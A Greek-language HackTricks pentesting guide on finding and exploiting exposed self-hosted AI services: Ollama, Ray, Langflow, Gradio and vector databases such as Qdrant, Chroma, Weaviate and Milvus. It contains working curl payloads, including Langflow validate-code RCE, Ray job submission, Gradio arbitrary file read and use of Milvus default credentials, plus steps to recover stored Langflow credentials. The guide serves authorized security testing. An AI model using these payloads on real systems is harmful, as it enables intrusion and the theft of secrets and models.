# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Εκτεθειμένες υπηρεσίες AI με αυτοφιλοξενία

{{#include ../banners/hacktricks-training.md}}

Οι ομάδες που δημιουργούν λειτουργίες AI συχνά εκτελούν τους δικούς τους μηχανισμούς εκτέλεσης μοντέλων, εργαλεία δημιουργίας πρακτόρων, διεπαφές χρήστη για επιδείξεις, υπολογιστικά συμπλέγματα και διανυσματικές βάσεις δεδομένων. Πολλά από αυτά τα εργαλεία σχεδιάστηκαν για φορητό υπολογιστή ή κλειστό εργαστηριακό δίκτυο, επομένως **δεν διαθέτουν έλεγχο ταυτότητας από προεπιλογή** ή παρέχονται με ενεργοποιημένη μια παράκαμψη ελέγχου ταυτότητας. Όταν μια τέτοια υπηρεσία είναι προσβάσιμη από τον εισβολέα, οι επιπτώσεις συνήθως εμπίπτουν σε μία από τις εξής κατηγορίες:

- Δωρεάν χρήση GPU και μοντέλων, καθώς και κλοπή ιδιωτικών μοντέλων.
- Διαρροή προτροπών, εγγράφων και ενσωματώσεων.
- Διαρροή μυστικών από το περιβάλλον της διεργασίας (κλειδιά παρόχων LLM, διαπιστευτήρια cloud).
- Εκτέλεση κώδικα, επειδή ορισμένα από αυτά τα API εκτελούν κώδικα **ως λειτουργία**.

Αυτή η σελίδα περιγράφει πώς να εντοπίζετε αυτές τις υπηρεσίες και τι να δοκιμάζετε σε κάθε τύπο API. Για τη θωράκιση ενός διακομιστή συμπερασμού που φιλοξενείται από εσάς και τη διαρροή του llama.cpp `/slots`, δείτε την ενότητα [Θωράκιση συμπερασμού LLM σε αυτοφιλοξενούμενο περιβάλλον](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Για κακόβουλα αρχεία μοντέλων, δείτε την ενότητα [Εκτέλεση απομακρυσμένου κώδικα (RCE) σε μοντέλα AI](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Αναγνώριση αποτυπώματος

Στείλτε αυτά τα αιτήματα χωρίς διαπιστευτήρια. Μια απάντηση JSON με τα αναμενόμενα πεδία αναγνωρίζει το προϊόν και συχνά την έκδοση, υποδεικνύοντας ποιους από τους παρακάτω ελέγχους εφαρμόζετε. Οι θύρες είναι οι τεκμηριωμένες προεπιλογές ή οι θύρες που χρησιμοποιούνται στα επίσημα παραδείγματα εκτέλεσης παραδειγμάτων.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Προϊόν | Συνήθης θύρα | Αίτημα χωρίς έλεγχο ταυτότητας | Τι το αναγνωρίζει |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON έκδοσης, λίστα τοπικών μοντέλων |
| Langflow | 7860 | `GET /api/v1/version` | JSON έκδοσης Langflow |
| Gradio | 7860 | `GET /config` | Διαμόρφωση εφαρμογής με την έκδοση Gradio και τα αναγνωριστικά στοιχείων |
| Πίνακας ελέγχου Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, λίστα υποβληθεισών εργασιών |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Τιμή heartbeat, έκδοση Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Έκδοση Qdrant, λίστα συλλογών |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Έκδοση Weaviate, κλάσεις |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Λίστα συλλογών ή σφάλμα ελέγχου ταυτότητας |

Αυτές οι υπηρεσίες συχνά δημοσιεύονται επίσης πίσω από αντίστροφο διακομιστή μεσολάβησης, κάτω από ένα πρόθεμα διαδρομής (για παράδειγμα `/ollama/` ή `/ray/`), οπότε επαναλάβετε τα αιτήματα με οποιοδήποτε πρόθεμα εντοπίσετε σε πακέτα JavaScript ή στην τεκμηρίωση API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API συμπερασμού και διαχείρισης μοντέλων χωρίς έλεγχο ταυτότητας

Οι μηχανές εκτέλεσης μοντέλων συνήθως εκθέτουν ένα ενιαίο REST API που συνδυάζει διαδρομές συμπερασμού με διαχειριστικές διαδρομές. Το Ollama είναι ένα χαρακτηριστικό παράδειγμα. Δεν διαθέτει ενσωματωμένο έλεγχο ταυτότητας και, από προεπιλογή, συνδέεται στη διεύθυνση `127.0.0.1:11434`, ενώ η `OLLAMA_HOST` αλλάζει τη διεύθυνση σύνδεσης.<sup>[[1]](#references)[[15]](#references)</sup> Η επίσημη εικόνα Docker ορίζει την τιμή `OLLAMA_HOST=0.0.0.0:11434` μέσα στο κοντέινερ, δηλώνει `EXPOSE 11434` και δεν περιλαμβάνει οδηγία `USER`, επομένως ο διακομιστής εκτελείται ως root στο κοντέινερ.<sup>[[16]](#references)</sup> Η εντολή `EXPOSE` δεν δημοσιεύει τη θύρα στον κεντρικό υπολογιστή, επομένως η προσβασιμότητα από τον κεντρικό υπολογιστή εξαρτάται από την ανάπτυξη. Οι τεκμηριωμένες εντολές `docker run` χρησιμοποιούν το `-p 11434:11434` και το Docker δημοσιεύει μια τέτοια αντιστοίχιση σε όλες τις διεπαφές του κεντρικού υπολογιστή, εκτός αν καθοριστεί μια IP κεντρικού υπολογιστή.<sup>[[17]](#references)[[18]](#references)</sup>

Τι προσφέρει σε έναν εισβολέα κάθε ομάδα διαδρομών:<sup>[[2]](#references)</sup>

| Διαδρομές | Επίπτωση χωρίς έλεγχο ταυτότητας |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Λίστα τοπικών και φορτωμένων μοντέλων, συμπεριλαμβανομένων ιδιωτικών προσαρμοσμένων μοντέλων |
| `POST /api/show` | Λεπτομέρειες μοντέλου, συμπεριλαμβανομένου του Modelfile, του προτύπου και της **υπόδειξης συστήματος** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Δωρεάν συμπερασμός στο υλικό του θύματος |
| `POST /api/pull`, `/api/push` | Αναγκαστική λήψη από τον διακομιστή ή αποστολή μοντέλου σε μητρώο που επιλέγει ο εισβολέας |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Δημιουργία, αντικατάσταση ή διαγραφή μοντέλων |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Μια λίστα μοντέλων που επιστρέφεται χωρίς διαπιστευτήρια αποδεικνύει ήδη την έκθεση. Τα προσαρμοσμένα μοντέλα συχνά περιέχουν ένα εσωτερικό μήνυμα συστήματος στο `/api/show`. Μια λήψη προς τον δικό σας διακομιστή αποδεικνύει ότι ο διακομιστής ανακτά manifests από μητρώα που επιλέγει ο επιτιθέμενος. Μια `/api/push` προς το δικό σας μητρώο μετατρέπει την έκθεση σε κλοπή μοντέλου. Μην καλείτε διαδρομές δημιουργίας ή διαγραφής σε πραγματικούς στόχους.

Οι λήψεις από μητρώα αποτελούν επίσης επιφάνεια επίθεσης στον αναλυτή, επειδή ο διακομιστής αποθηκεύει blobs χρησιμοποιώντας τιμές από το απομακρυσμένο manifest. Στο Probllama (CVE-2024-37032, διορθώθηκε στο Ollama 0.1.34), το `digest` του manifest χρησιμοποιούνταν ως όνομα αρχείου χωρίς επικύρωση. Έτσι, ένα κακόβουλο μητρώο μπορούσε να γράψει αρχεία έξω από τον κατάλογο blobs χρησιμοποιώντας ακολουθίες `../`. Η προώθηση ενός εμφυτευμένου manifest, του οποίου το digest παρέπεμπε σε τοπικό αρχείο, διέρρευσε αυτό το αρχείο στο μητρώο του επιτιθέμενου. Η Wiz πέτυχε απομακρυσμένη εκτέλεση κώδικα (RCE) στο Docker, όπου ο διακομιστής εκτελείται ως root, γράφοντας μια κοινόχρηστη βιβλιοθήκη και προσθέτοντάς την στο `/etc/ld.so.preload`, και στη συνέχεια καλώντας το `/api/chat`, ώστε να τη φορτώσει μια νέα διεργασία.<sup>[[15]](#references)</sup> Όταν ένας runner μπορεί να πραγματοποιεί λήψεις από αυθαίρετα μητρώα, ελέγξτε πώς μετατρέπει τα πεδία του manifest σε διαδρομές.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API που εκτελούν κώδικα εκ σχεδιασμού

Σχετικό: [παρακάμψεις κώδικα ροής εργασιών ανά αίτημα στο Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API υποβολής εργασιών

Τα κατανεμημένα πλαίσια υπολογισμού έχουν ως κύριο χαρακτηριστικό την εκτέλεση κώδικα. Το API εργασιών Ray στη θύρα του πίνακα εργαλείων (8265) δέχεται μια εντολή κελύφους `entrypoint` και την εκτελεί στο σύμπλεγμα.<sup>[[19]](#references)</sup> Η έρευνα Oligo ShadowRay αναφέρει ότι το API εργασιών δεν διαθέτει εξουσιοδότηση και ότι ο πίνακας εργαλείων δεσμεύεται στη διεύθυνση `0.0.0.0`. Η σχετική CVE-2023-48022 αμφισβητείται, επειδή το Ray αναμένεται να εκτελείται μόνο μέσα σε ελεγχόμενο δίκτυο.<sup>[[20]](#references)</sup> Το Ray πρόσθεσε προαιρετική αυθεντικοποίηση με διακριτικό (`RAY_AUTH_MODE=token`) στην έκδοση 2.52.0. Το Ray 2.59 την ενεργοποιεί από προεπιλογή για τοπικά συμπλέγματα που εκκινούν με το `ray.init()`· το `ray start --head` μπορεί να εκκινήσει χωρίς αυθεντικοποίηση, αν δεν υπάρχει διαθέσιμο διακριτικό. Το Ray τεκμηριώνει ευρύτερη διάθεση της αυθεντικοποίησης από προεπιλογή για την έκδοση 2.61, οπότε ελέγξτε την έκδοση και τη λειτουργία εκκίνησης που έχουν αναπτυχθεί αντί να θεωρείτε ότι ο πίνακας εργαλείων είναι ανοιχτός.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Οι πίνακες εργαλείων αυτού του είδους διαθέτουν επίσης βοηθητικές διαδρομές που αξίζει να ελεγχθούν σε παλαιότερες εκδόσεις. Πριν από το Ray 2.8.1, το `/log_proxy?url=` πραγματοποιούσε λήψη από οποιαδήποτε διεύθυνση HTTP(S) (SSRF προς μεταδεδομένα cloud), ενώ το `/api/v0/logs/file` δεχόταν αυθαίρετη διαδρομή `filename`· και τα δύο χωρίς αυθεντικοποίηση.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Τελικά σημεία «επικύρωσης» κώδικα που εκτελούν ορισμούς συναρτήσεων

Οι δημιουργοί πρακτόρων που δέχονται προσαρμοσμένα στοιχεία Python μερικές φορές «επικυρώνουν» τον κώδικα αναλύοντάς τον με το `ast` και εκτελώντας μόνο τους ορισμούς συναρτήσεων με το `exec()`. Αυτό δεν είναι ασφαλές. Η Python αξιολογεί τους **διακοσμητές και τις προεπιλεγμένες τιμές ορισμάτων κατά τον ορισμό της συνάρτησης**, επομένως κώδικας που τοποθετείται εκεί εκτελείται ακόμη κι αν δεν εκτελεστεί ποτέ το σώμα της συνάρτησης. Το `POST /api/v1/validate/code` του Langflow λειτουργούσε έτσι και δεν απαιτούσε αυθεντικοποίηση πριν από την έκδοση 1.3.0 (CVE-2025-3248). Αν προκληθεί εξαίρεση που περιέχει την έξοδο της εντολής, το τελικό σημείο επιστρέφει την έξοδο στην απόκριση:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Ελέγξτε κάθε τελικό σημείο που μεταγλωττίζει, αναλύει στατικά ή «ελέγχει» κώδικα χρήστη για αυτό το μοτίβο και προτιμήστε μια κλήση επιστροφής DNS ως απόδειξη.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Ανάκτηση κρυπτογραφημένων μεταβλητών του Langflow

Αφού αποκτήσετε δυνατότητα εκτέλεσης κώδικα στη διεργασία του Langflow, αναζητήστε τη βάση δεδομένων του και το μυστικό της εγκατάστασης στο `LANGFLOW_SECRET_KEY` ή στο αρχείο `secret_key` που δημιουργήθηκε.<sup>[[34]](#references)[[37]](#references)</sup> Το αρχείο εντοπίστηκε στη διαδρομή `/app/data/.cache/langflow/secret_key` σε ένα αναφερόμενο κοντέινερ, αλλά και οι δύο διαδρομές εξαρτώνται από την εγκατάσταση.<sup>[[34]](#references)</sup> Το Langflow κρυπτογραφεί με Fernet τις εγγραφές τύπου `Credential` στον πίνακα `variable` του.<sup>[[34]](#references)[[36]](#references)</sup> Υποβάλετε ερώτημα για αυτές τις εγγραφές και χρησιμοποιήστε το `user_id` για να προσδιορίσετε τον κάτοχο κάθε αποθηκευμένου μυστικού.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Χρησιμοποιήστε τη βοηθητική συνάρτηση αποκρυπτογράφησης της εγκατεστημένης έκδοσης του Langflow αντί να δώσετε απευθείας το μυστικό της εγκατάστασης στο Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Μέχρι και την έκδοση 1.10.0, σύντομα μυστικά (λιγότεροι από 32 χαρακτήρες) παρήγαν κλειδί Fernet μέσω του αρχικοποιημένου Python `random`. Από την έκδοση 1.10.1, η νέα κρυπτογράφηση παράγει το κλειδί με SHA-256, ενώ η `get_fernet_for_decryption()` μπορεί να διαβάσει παλαιότερα κρυπτοκείμενα, χρησιμοποιώντας εναλλακτικά ένα κλειδί παλαιού τύπου.<sup>[[34]](#references)[[35]](#references)</sup> Τα μεγαλύτερα μυστικά ακολουθούν ξεχωριστό κλάδο συμπλήρωσης base64, οπότε η σωστή παραγωγή του κλειδιού εξαρτάται τόσο από το μήκος του όσο και από την έκδοση.<sup>[[34]](#references)[[35]](#references)</sup> Για να συνεχίσετε την πρόσβαση από το ίδιο κοντέινερ, δείτε την [έκθεση υποδοχών χρόνου εκτέλεσης](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) και τα [μεταδεδομένα παρουσίας στο cloud](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Διαδρομές αυτόματης σύνδεσης και προεπιλεγμένου διακριτικού υπερχρήστη

Τα εργαλεία για έναν χρήστη συχνά παρέχονται με μια συντόμευση που συνδέει κάθε επισκέπτη ως διαχειριστή. Στο Langflow, όταν είναι ενεργοποιημένο το `AUTO_LOGIN`, το `GET /api/v1/auto_login` επιστρέφει διακριτικά για τον προεπιλεγμένο υπερχρήστη σε οποιονδήποτε καλεί τη διαδρομή. Όταν είναι απενεργοποιημένο, η διαδρομή απαντά `Auto login is disabled.`.<sup>[[23]](#references)</sup> Το Langflow OSS 1.0.0 έως 1.10.0 το είχε ενεργοποιημένο από προεπιλογή (CVE-2026-9103). Ο συνδυασμός του με την παραπάνω διαδρομή επικύρωσης κώδικα, η οποία απαιτεί έλεγχο ταυτότητας, αποκαθιστά την απομακρυσμένη εκτέλεση κώδικα χωρίς έλεγχο ταυτότητας (CVE-2026-9198, αναφέρθηκε από τον Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Τα τρέχοντα επίσημα πακέτα εκδόσεων και οι εικόνες Docker απενεργοποιούν την αυτόματη σύνδεση και απαιτούν κωδικό πρόσβασης υπερχρήστη, αλλά οι κλάδοι ανάπτυξης εξακολουθούν να την έχουν ενεργοποιημένη.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Ακόμη και χωρίς εκτέλεση κώδικα, ένα διακριτικό υπερχρήστη παρέχει πρόσβαση σε κάθε ροή και στα αποθηκευμένα διαπιστευτήρια παρόχων. Για έναν σχετικό έλεγχο προαπαιτούμενων στοιχείων σε αυτοματοποιημένες δοκιμές, δείτε το [Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Διαδρομές εξυπηρέτησης αρχείων και RPC σε περιβάλλοντα επίδειξης ML

Τα πλαίσια εργασίας για επιδείξεις ML εξυπηρετούν αρχεία που έχουν μεταφορτωθεί ή δημιουργηθεί μέσω μιας γενικής διαδρομής και επιτρέπουν στο frontend να καλεί βοηθητικές συναρτήσεις στοιχείων από την πλευρά του διακομιστή. Το Gradio διαθέτει τα `/config`, `/upload` και `/file=<path>` για αυτό.<sup>[[5]](#references)</sup> Αξίζει να ελέγξετε τα εξής δύο μοτίβα σε κάθε παρόμοιο πλαίσιο εργασίας:

- **Διάσχιση καταλόγου από υποκατάλογο μεταφόρτωσης:** αν η διαδρομή αρχείου ελέγχει μόνο ότι η διαδρομή ξεκινά μέσα στον προσωρινό φάκελο, μεταφορτώστε ένα αρχείο για να δημιουργήσετε έναν υποκατάλογο και, στη συνέχεια, βγείτε από αυτόν με `../` ή `%2e%2e%2f`. Το Gradio 4.0 έως 4.10 (CVE-2023-51449) ήταν ευάλωτο σε αυτό το μοτίβο.<sup>[[26]](#references)[[27]](#references)</sup> Στείλτε το αίτημα με `curl --path-as-is`, ώστε ο πελάτης να μην κανονικοποιήσει τη διαδρομή.
- **Αυθαίρετη κλήση μεθόδων:** ένα τελικό σημείο που καλεί `getattr(component, fn_name)` με είσοδο χρήστη επιτρέπει στον εισβολέα να καλέσει εσωτερικές βοηθητικές συναρτήσεις. Πριν από την έκδοση 4.13.0, το `/component_server` του Gradio έκανε ακριβώς αυτό. Στις εκδόσεις 4.3 έως 4.12, η `move_resource_to_block_cache` αντέγραφε οποιοδήποτε τοπικό αρχείο στην κρυφή μνήμη, απ' όπου μπορούσε να ληφθεί μέσω του `/file=`. Στις εκδόσεις 3.47 έως 3.50.2, άλλες βοηθητικές συναρτήσεις επέτρεπαν την ανάγνωση αρχείων και SSRF με πλήρη ανάγνωση.<sup>[[26]](#references)[[28]](#references)</sup> Ένας διορθωμένος διακομιστής απαντά `Function not found.` για βοηθητικές συναρτήσεις που δεν έχουν χαρακτηριστεί ως συναρτήσεις διακομιστή.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Στο Hugging Face Spaces, τα μυστικά του Space είναι μεταβλητές περιβάλλοντος, επομένως το `/proc/self/environ` είναι το σημαντικότερο αρχείο. Η Horizon3 το διάβασε με μια κεφαλίδα HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Βάσεις δεδομένων διανυσμάτων που χρησιμοποιούνται από RAG

Το RAG αποθηκεύει τμήματα των αρχικών εγγράφων, τις ενσωματώσεις τους και τα μεταδεδομένα σε μια βάση δεδομένων διανυσμάτων, και ο βοηθός τοποθετεί τα κορυφαία αποτελέσματα στην προτροπή του. Επομένως, η πρόσβαση ανάγνωσης διαρρέει το **απλό κείμενο ιδιωτικών εγγράφων**. Η πρόσβαση εγγραφής επιτρέπει στον εισβολέα να εισαγάγει τμήματα που ανακτώνται αργότερα στις προτροπές άλλων χρηστών, κάτι που συνιστά επίμονη έμμεση έγχυση προτροπών (βλ. [AI Prompts](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Για βάσεις δεδομένων διανυσμάτων που φιλοξενούνται τοπικά, ελέγξτε αν έχει ρυθμιστεί ο έλεγχος ταυτότητας ή αν είναι ενεργοποιημένη η ανώνυμη πρόσβαση:

- **Qdrant**: οι αυτοφιλοξενούμενες εγκαταστάσεις δέχονται συνδέσεις σε όλες τις διεπαφές χωρίς έλεγχο ταυτότητας. Όταν έχει ρυθμιστεί, το κλειδί αποστέλλεται στην κεφαλίδα `api-key` ή ως `Authorization: Bearer`. Μπορεί να υπάρχουν κλειδιά μόνο για ανάγνωση και κλειδιά ανά συλλογή.<sup>[[11]](#references)</sup>
- **Chroma**: ο έλεγχος ταυτότητας είναι απενεργοποιημένος από προεπιλογή. Ο έλεγχος ταυτότητας με διακριτικό χρησιμοποιεί το `Authorization` ή το `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: όταν είναι ενεργοποιημένη η ανώνυμη πρόσβαση, τα αιτήματα χωρίς διαπιστευτήρια ταυτοποιούνται ως `user: anonymous` και αποκτούν τα δικαιώματα που έχει αυτός ο χρήστης.<sup>[[30]](#references)</sup>
- **Milvus**: ο έλεγχος ταυτότητας είναι απενεργοποιημένος, εκτός αν το `common.security.authorizationEnabled` έχει την τιμή `true`. Όταν είναι ενεργοποιημένος, ο προεπιλεγμένος χρήστης `root` έχει τον κωδικό πρόσβασης `Milvus` και η μορφή του διακριτικού είναι `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Μια απόκριση που περιέχει ιδιωτικά δεδομένα χωρίς διαπιστευτήρια υποδεικνύει έκθεση. Όταν είναι ενεργοποιημένος ο έλεγχος ταυτότητας, αξιολογήστε ξεχωριστά τυχόν αμετάβλητο προεπιλεγμένο λογαριασμό:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Ελέγξτε αν τα ωφέλιμα φορτία περιέχουν κείμενο εγγράφων, αναγνωριστικά χρηστών ή ονόματα μισθωτών. Για να δείξετε ότι υπάρχει δυνατότητα εγγραφής χωρίς να αλλοιώσετε δεδομένα παραγωγής, δημιουργήστε και διαγράψτε αμέσως μια κενή συλλογή με σαφές όνομα, και μόνο όταν το επιτρέπει το εύρος της δοκιμής.

Ο έλεγχος ταυτότητας σε αυτούς τους διακομιστές μπορεί επίσης να γίνεται πολύ αργά. Στον διακομιστή FastAPI της Python για το Chroma (1.0.0 έως τουλάχιστον 1.5.8, CVE-2026-45829), η διαδρομή δημιουργίας συλλογής κατασκεύαζε τη συνάρτηση ενσωμάτωσης που παρείχε ο πελάτης πριν από τον έλεγχο ταυτότητας. Μια διαμόρφωση που παρέπεμπε σε μοντέλο Hugging Face ελεγχόμενο από εισβολέα, με `trust_remote_code: true`, εκτελούσε τον κώδικα του εισβολέα ακόμη κι όταν το αίτημα απορριπτόταν. Το frontend Rust δεν επηρεάστηκε.<sup>[[32]](#references)</sup> Όταν ένα αίτημα περιλαμβάνει διαμόρφωση μοντέλου ή πρόσθετου, δοκιμάστε το χωρίς διαπιστευτήρια και παρακολουθήστε για εξερχόμενη λήψη από το αποθετήριο μοντέλων σας.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Συχνές ερωτήσεις για το Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Τεκμηρίωση API του Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [README του Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Πηγαίος κώδικας του Langflow - τελικά σημεία API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Πηγαίος κώδικας του Gradio - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Πηγαίος κώδικας του Gradio - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Πηγαίος κώδικας του Ray - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, εκδόσεις 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Πηγαίος κώδικας του Chroma - προεπιλογές πελάτη Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Πηγαίος κώδικας του Chroma - διαδρομές διακομιστή FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Ασφάλεια](https://qdrant.tech/documentation/security/)
- [12] [Προδιαγραφή OpenAPI του Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Προδιαγραφή OpenAPI του Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Σύνδεση σε διακομιστή Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Ευπάθεια απομακρυσμένης εκτέλεσης κώδικα στο Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile του Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Τεκμηρίωση Docker του Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [REST API εργασιών του Ray](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: Η πρώτη γνωστή εκστρατεία επίθεσης με στόχο φόρτους εργασίας AI που εκμεταλλεύτηκε συστήματα στον πραγματικό κόσμο](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Έλεγχος ταυτότητας με διακριτικό Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Μη ασφαλές σε κάθε ταχύτητα: Κατάχρηση της Python Exec για απομακρυσμένη εκτέλεση κώδικα χωρίς έλεγχο ταυτότητας στο Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Πηγαίος κώδικας Langflow - δρομολογητής σύνδεσης](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Εκμετάλλευση ευπαθειών ανάγνωσης αρχείων στο Gradio για την κλοπή μυστικών από τα Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Ενημερωτικό δελτίο ασφαλείας Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Δέσμευση διόρθωσης του Gradio για το `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Έλεγχος ταυτότητας εγγενής στο Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Έλεγχος ταυτότητας](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Έλεγχος ταυτότητας χρήστη](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - Το ChromaToast διατέθηκε πριν από τον έλεγχο ταυτότητας](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Δελτίο ασφαλείας της IBM - Απομακρυσμένη εκτέλεση κώδικα χωρίς έλεγχο ταυτότητας μέσω παράκαμψης αυτόματης σύνδεσης και επικύρωσης κώδικα (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Συμβουλευτική ανακοίνωση για το Langflow — αδύναμη παραγωγή κλειδιού Fernet και ανάκτηση διαπιστευτηρίων](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Πηγή παραγωγής κλειδιού ελέγχου ταυτότητας και αποκρυπτογράφησης του Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Πηγή αποθήκευσης μεταβλητών Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Ίδιος εισβολέας, διαφορετική πόρτα](https://www.vulncheck.com/blog/microsoft-secret-hunter)
